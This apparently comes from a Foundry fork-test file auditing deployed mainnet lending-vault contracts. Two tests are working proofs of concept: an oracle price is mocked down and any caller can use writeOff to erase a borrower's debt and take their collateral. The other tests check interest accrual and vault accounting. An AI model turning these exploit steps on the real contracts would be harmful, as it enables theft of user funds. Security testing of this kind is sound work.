// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import "forge-std/Test.sol";

interface ILender {
    function adjust(address, int, int) external;
    function writeOff(address, address) external returns (bool);
    function accrueInterest() external;
    function getDebtOf(address) external view returns (uint);
    function collateralBalances(address) external view returns (uint);
    function lastAccrue() external view returns (uint40);
    function totalFreeDebt() external view returns (uint);
    function totalPaidDebt() external view returns (uint);
    function freePsmAssets() external view returns (uint);
    function interestModel() external view returns (address);
    function getCollateralPrice() external view returns (uint, bool, bool);
    function liquidate(address, uint, uint) external returns (uint);
    function getPendingInterest() external view returns (uint);
}
interface IVault {
    function deposit(uint, address) external returns (uint);
    function totalAssets() external view returns (uint);
    function totalSupply() external view returns (uint);
    function convertToShares(uint) external view returns (uint);
}
interface IERC20 {
    function balanceOf(address) external view returns (uint);
    function approve(address, uint) external returns (bool);
    function decimals() external view returns (uint8);
}
interface IFeed {
    function latestRoundData() external view returns (uint80, int, uint, uint, uint80);
}

contract MonolithForkTest is Test {
    address constant LENDER = 0xf8B349dA9244253288f6853835e6582955FD49c9;
    address constant VAULT = 0x3FF361197036Ae1d24B939146D8a449A80F8427d;
    address constant COLL = 0x08d23468A467d2bb86FaE0e32F247A26C7E2e994;
    address constant FEED = 0x5221571fb2C1EB20E905110fbAd3A274529f58af;
    address constant COIN = 0x5377680B5986296AA4F9e684e5315a4F24832e56;
    address constant ATTACKER = address(0xBEEF);

    function setUp() public {
        vm.createSelectFork("https://ethereum-rpc.publicnode.com", 26511057);
    }

    function _mockPrice(uint8 feedDec, int answer) internal {
        (, , uint updatedAt, ) = (0, 0, block.timestamp, 0);
        vm.mockCall(FEED, abi.encodeWithSelector(IFeed.latestRoundData.selector),
            abi.encode(uint80(1), answer, updatedAt, updatedAt, uint80(1)));
    }

    // T1: writeOff permissionless -> debt zeroed, residual collateral handed to caller for free
    function test_T1_writeOff_permissionless() public {
        deal(COLL, ATTACKER, 10_000e18);
        vm.startPrank(ATTACKER);
        IERC20(COLL).approve(LENDER, type(uint).max);
        ILender(LENDER).adjust(ATTACKER, int(10_000e18), int(3_000e18));
        vm.stopPrank();
        uint debt0 = ILender(LENDER).getDebtOf(ATTACKER);
        assertGt(debt0, 0, "no debt");
        uint lb = IERC20(COLL).balanceOf(LENDER); assertGt(lb, 0); lb;

        // keep the branch solvent system-wide (donated collateral) and crash sINV to $0.000001
        deal(COLL, LENDER, 5_000_000e18);
        _mockPrice(8, 100); // 100 / 1e8 -> price 1e-6 USD
        (uint p, bool ro, bool allow) = ILender(LENDER).getCollateralPrice();
        emit log_named_uint("price(norm 1e18)", p);
        emit log_named_uint("reduceOnly", ro ? 1 : 0);
        emit log_named_uint("allowLiquidations", allow ? 1 : 0);

        address thief = address(0xBAD);
        uint collBefore = IERC20(COLL).balanceOf(thief);
        vm.prank(thief);
        bool written = ILender(LENDER).writeOff(ATTACKER, thief);

        emit log_named_uint("writtenOff", written ? 1 : 0);
        emit log_named_uint("debt_after", ILender(LENDER).getDebtOf(ATTACKER));
        emit log_named_uint("thief_collateral", IERC20(COLL).balanceOf(thief) - collBefore);
        assertTrue(written, "writeOff did not fire");
        assertEq(ILender(LENDER).getDebtOf(ATTACKER), 0, "debt not zeroed");
        assertEq(IERC20(COLL).balanceOf(thief), 10_000e18, "collateral not seized");
    }

    // T1b: writeOff fires without any donated cushion too — reduceOnly does not gate it
    function test_T1b_writeOff_fires_without_donation() public {
        deal(COLL, ATTACKER, 10_000e18);
        vm.startPrank(ATTACKER);
        IERC20(COLL).approve(LENDER, type(uint).max);
        ILender(LENDER).adjust(ATTACKER, int(10_000e18), int(3_000e18));
        vm.stopPrank();
        _mockPrice(8, 1_000); // $0.00001 -> borrower 100x+ underwater
        (uint p, bool ro, bool allow) = ILender(LENDER).getCollateralPrice();
        emit log_named_uint("price", p);
        emit log_named_uint("reduceOnly", ro ? 1 : 0);
        uint d0 = ILender(LENDER).getDebtOf(ATTACKER);
        vm.prank(address(0xBAD));
        bool w = ILender(LENDER).writeOff(ATTACKER, address(0xBAD));
        emit log_named_uint("writtenOff_T1b", w ? 1 : 0);
        emit log_named_uint("debt_before_T1b", d0);
        emit log_named_uint("debt_after_T1b", ILender(LENDER).getDebtOf(ATTACKER));
        emit log_named_uint("allow", allow ? 1 : 0);
        assertTrue(w, "writeOff did not fire without donation");
        assertEq(ILender(LENDER).getDebtOf(ATTACKER), 0, "debt not zeroed");
        assertEq(IERC20(COLL).balanceOf(address(0xBAD)), 10_000e18, "collateral not seized");
    }

    // T2: silent catch leaves stale index / unaccrued interest
    function test_T2_accrue_catch_swallowed() public {
        bytes memory sel = abi.encodeWithSignature(
            "calculateInterest(uint256,uint256,uint256,uint256,uint256,uint256,uint256)");
        address im = ILender(LENDER).interestModel();
        vm.mockCallRevert(im, sel, "boom");
        uint40 last0 = ILender(LENDER).lastAccrue();
        uint assets0 = IVault(VAULT).totalAssets();
        uint bal0 = IERC20(COIN).balanceOf(VAULT);
        vm.warp(block.timestamp + 60 days);
        ILender(LENDER).accrueInterest(); // must NOT revert
        uint40 last1 = ILender(LENDER).lastAccrue();
        emit log_named_uint("lastAccrue_unchanged", last1 == last0 ? 1 : 0);
        emit log_named_uint("totalAssets_while_reverting", IVault(VAULT).totalAssets());
        emit log_named_uint("vault_coin_balance", IERC20(COIN).balanceOf(VAULT));
        assertEq(last1, last0, "index advanced despite revert");
        assertEq(IVault(VAULT).totalAssets(), bal0, "pending interest counted while model reverts");
        vm.clearMockedCalls();
        ILender(LENDER).accrueInterest();
        emit log_named_uint("assets_after_real_accrue", IVault(VAULT).totalAssets());
        assertGt(IVault(VAULT).totalAssets(), assets0, "interest never minted");
    }

    // T3: price==0 -> price=1, but liquidations disabled
    function test_T3_zero_price_path() public {
        vm.mockCall(FEED, abi.encodeWithSelector(IFeed.latestRoundData.selector),
            abi.encode(uint80(1), int(0), block.timestamp, block.timestamp, uint80(1)));
        (uint p, bool ro, bool allow) = ILender(LENDER).getCollateralPrice();
        emit log_named_uint("price_when_answer0", p);
        emit log_named_uint("reduceOnly", ro ? 1 : 0);
        emit log_named_uint("allowLiquidations", allow ? 1 : 0);
        assertEq(p, 1, "price not pinned to 1 wei");
        assertFalse(allow, "liquidations allowed with invalid price");
        vm.prank(address(0xBAD));
        vm.expectRevert(bytes("liquidations disabled"));
        ILender(LENDER).liquidate(ATTACKER, 1e18, 0);
    }

    // T4: totalAssets = balance + pending; after accrue no double counting
    function test_T4_totalAssets_pending() public {
        uint pending0 = ILender(LENDER).getPendingInterest();
        uint bal0 = IERC20(COIN).balanceOf(VAULT);
        uint assets0 = IVault(VAULT).totalAssets();
        emit log_named_uint("pending", pending0);
        emit log_named_uint("balance", bal0);
        assertEq(assets0, bal0 + pending0, "totalAssets != balance+pending");

        vm.warp(block.timestamp + 30 days);
        uint pending1 = ILender(LENDER).getPendingInterest();
        emit log_named_uint("pending_30d", pending1);
        ILender(LENDER).accrueInterest();
        uint bal1 = IERC20(COIN).balanceOf(VAULT);
        uint assets1 = IVault(VAULT).totalAssets();
        emit log_named_uint("balance_after_accrue", bal1);
        assertEq(assets1, bal1, "double count after accrue");

        // deposit at this NAV must not shift price per share for incumbents
        deal(COIN, address(0xD00D), 50_000e18);
        uint supply0 = IVault(VAULT).totalSupply();
        uint ppsBefore = assets1 * 1e18 / supply0;
        uint shares = IVault(VAULT).convertToShares(50_000e18);
        vm.startPrank(address(0xD00D));
        IERC20(COIN).approve(VAULT, type(uint).max);
        IVault(VAULT).deposit(50_000e18, address(0xD00D));
        vm.stopPrank();
        uint ppsAfter = IVault(VAULT).totalAssets() * 1e18 / IVault(VAULT).totalSupply();
        emit log_named_uint("pps_before", ppsBefore);
        emit log_named_uint("pps_after", ppsAfter);
        assertApproxEqAbs(ppsAfter, ppsBefore, 1e6, "deposit diluted incumbents");
        shares;
    }
}
